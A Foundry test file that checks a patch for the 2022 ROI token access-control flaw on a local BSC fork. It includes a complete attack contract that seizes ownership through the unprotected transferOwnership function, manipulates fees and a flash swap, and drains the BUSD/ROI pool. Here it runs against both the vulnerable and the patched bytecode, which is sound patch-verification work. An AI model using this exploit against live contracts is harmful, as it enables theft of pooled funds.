// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the ROI token (Sept 2022) broken access control.
//
// The fix (patch/fix.diff): ROIToken.transferOwnership() gets the `onlyOwner` modifier
// that renounceOwnership(), lock() and every setter already carry. The patched runtime
// in patch/runtime/<address>.hex is the patched source (patch/src/ROIToken.sol) compiled
// with the on-chain contract's exact compiler settings, immutables carried over; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-09-ROI_exp --match-path test/ROI_patch.sol -vv

interface IROI {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
    function owner() external view returns (address);
    function transferOwnership(address) external;
    function setTaxFeePercent(uint256) external;
    function setBuyFee(uint256, uint256) external;
    function setSellFee(uint256, uint256) external;
    function setLiquidityFeePercent(uint256) external;
    function excludeFromReward(address) external;
    function includeInReward(address) external;
    function _taxFee() external view returns (uint256);
}

interface IPair {
    function swap(uint256, uint256, address, bytes calldata) external;
    function sync() external;
}

interface IRouter {
    function swapETHForExactTokens(uint256, address[] calldata, address, uint256)
        external
        payable
        returns (uint256[] memory);
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint256,
        uint256,
        address[] calldata,
        address,
        uint256
    ) external;
}

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
}

IROI constant ROI = IROI(0xE48b75dc1b131fd3A8364b0580f76eFD04cF6e9c);
IERC20Like constant BUSD = IERC20Like(0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56);
address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IPair constant PAIR = IPair(0x745D6Dd206906dd32b3f35E00533AD0963805124); // BUSD/ROI

/// The DeFiHackLabs attack from test/ROI_exp.sol (testExploit + pancakeCall), moved
/// into its own contract so it can run against both versions.
contract ROIAttacker {
    function run() external payable {
        address[] memory path = new address[](3);
        path[0] = WBNB;
        path[1] = address(BUSD);
        path[2] = address(ROI);
        ROUTER.swapETHForExactTokens{value: 5 ether}(111_291_832_999_209, path, address(this), block.timestamp);

        ROI.transferOwnership(address(this)); // Broken Access Control
        ROI.setTaxFeePercent(0);
        ROI.setBuyFee(0, 0);
        ROI.setSellFee(0, 0);
        ROI.setLiquidityFeePercent(0);

        ROI.excludeFromReward(address(0x575e2Cd07E4d6CCBcA708D64b4ba45521A2C0722));
        ROI.excludeFromReward(address(0x216FC1D66677c9A778C60E6825189508b9619908));
        ROI.excludeFromReward(address(0x61708418F929f264Edd312aDC7089eB9d69cEd9C));
        ROI.excludeFromReward(address(0xC81DC8F793415B80d7Ee604e936B79D85BD771B6));
        ROI.excludeFromReward(address(0x19af64CFB666d7Df8C69F884CDf5d42c0e1F9D0C));
        ROI.excludeFromReward(address(0xA982444d884e00C7dFBBCB90e7a705E567853d0E));
        ROI.excludeFromReward(address(0x899045B0B52d55Be0210A1046a01B99C78E44540));
        ROI.excludeFromReward(address(0xDdda7b2D1B9EbafD37c434b90a09fca6d014682F));
        ROI.excludeFromReward(address(0xf3C7107024e4935FbFd9f665cF5321146DfBD9a8));
        ROI.excludeFromReward(address(0x6f84160a01f3D4005eB50582d14F17B72575A80A));
        ROI.excludeFromReward(address(0x143B8568B1ef2F22f3A67229E80DCF0e6fe9bf96));
        ROI.excludeFromReward(address(0x16A31000295d1846F16B8F1aee3AeDC6b2cB730b));
        ROI.excludeFromReward(address(ROI));
        ROI.excludeFromReward(address(this));

        uint256 roiBal = ROI.balanceOf(address(this));
        ROI.transfer(address(PAIR), roiBal - 100_000e9);

        ROI.setTaxFeePercent(99);
        PAIR.swap(4_343_012_692_003_417, 0, address(this), "3030");

        ROI.setTaxFeePercent(0);
        ROI.includeInReward(address(this));

        PAIR.sync();
        path[0] = address(ROI);
        path[2] = WBNB;
        ROI.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForETHSupportingFeeOnTransferTokens(
            3_986_806_268_542_825, 0, path, address(this), block.timestamp
        );

        (bool ok,) = msg.sender.call{value: address(this).balance}("");
        require(ok, "transfer failed");
    }

    function pancakeCall(address, uint256, uint256, bytes calldata data) external {
        require(keccak256(data) == keccak256("3030"), "Invalid PancakeSwap Callback");
        ROI.transfer(address(PAIR), ROI.balanceOf(address(this)));
    }

    receive() external payable {}
}

contract ROIPatchTest is Test {
    uint256 constant SEED = 5 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xe48b75dc1b131fd3a8364b0580f76efd04cf6e9c.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 21_143_795);
        vm.label(address(ROI), "ROI");
        vm.label(address(PAIR), "BUSD/ROI Pair");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(ROI), code);
    }

    receive() external payable {}

    /// Control: the unpatched token is taken over and the BUSD/ROI pool is drained.
    function test_vulnerable_ownershipSeizedAndPoolDrained() public {
        uint256 pairBusdBefore = BUSD.balanceOf(address(PAIR));
        ROIAttacker attacker = new ROIAttacker();
        vm.deal(address(this), SEED);
        attacker.run{value: SEED}();

        emit log_named_decimal_uint("vulnerable: attacker BNB", address(this).balance, 18);
        emit log_named_decimal_uint(
            "vulnerable: pair BUSD lost", pairBusdBefore - BUSD.balanceOf(address(PAIR)), 18
        );
        assertEq(ROI.owner(), address(attacker), "attacker became owner");
        assertGt(address(this).balance, SEED + 100 ether, "vulnerable ROI should be drained");
    }

    /// The patched token: the same attack reverts at transferOwnership and nothing changes.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        address ownerBefore = ROI.owner();
        uint256 taxBefore = ROI._taxFee();
        uint256 pairBusdBefore = BUSD.balanceOf(address(PAIR));
        uint256 pairRoiBefore = ROI.balanceOf(address(PAIR));

        ROIAttacker attacker = new ROIAttacker();
        vm.deal(address(this), SEED);
        vm.expectRevert("Ownable: caller is not the owner");
        attacker.run{value: SEED}();

        emit log_named_address("patched: owner after attack", ROI.owner());
        emit log_named_decimal_uint("patched: pair BUSD after", BUSD.balanceOf(address(PAIR)), 18);
        assertEq(ROI.owner(), ownerBefore, "ownership unchanged");
        assertEq(ROI._taxFee(), taxBefore, "tax fee unchanged");
        assertEq(BUSD.balanceOf(address(PAIR)), pairBusdBefore, "pool keeps its BUSD");
        assertEq(ROI.balanceOf(address(PAIR)), pairRoiBefore, "pool keeps its ROI");
        assertEq(address(this).balance, SEED, "attacker keeps only its seed");
    }

    /// The patch keeps ownership transfer working for the real owner, and only for it.
    function test_patched_ownerCanStillTransferOwnership() public {
        _applyPatch();
        address owner = ROI.owner();
        address newOwner = makeAddr("newOwner");
        address stranger = makeAddr("stranger");

        vm.prank(stranger);
        vm.expectRevert("Ownable: caller is not the owner");
        ROI.transferOwnership(stranger);

        vm.prank(owner);
        ROI.transferOwnership(newOwner);
        assertEq(ROI.owner(), newOwner, "owner handed over");

        vm.prank(owner);
        vm.expectRevert("Ownable: caller is not the owner");
        ROI.transferOwnership(owner); // the old owner lost its rights

        vm.prank(newOwner);
        ROI.setTaxFeePercent(3); // the new owner can use the admin surface
        assertEq(ROI._taxFee(), 3);
    }

    /// Ordinary token transfers are unaffected by the patch.
    function test_patched_transfersStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        address[] memory path = new address[](3);
        path[0] = WBNB;
        path[1] = address(BUSD);
        path[2] = address(ROI);
        vm.deal(alice, 1 ether);
        vm.prank(alice);
        ROUTER.swapETHForExactTokens{value: 1 ether}(1_000e9, path, alice, block.timestamp);
        uint256 aliceBal = ROI.balanceOf(alice);
        assertGt(aliceBal, 0, "alice bought ROI");

        vm.prank(alice);
        ROI.transfer(bob, aliceBal / 2);
        assertGt(ROI.balanceOf(bob), 0, "bob received ROI");
        assertLe(ROI.balanceOf(bob), aliceBal / 2, "bob gets at most the amount sent (after fees)");
    }
}
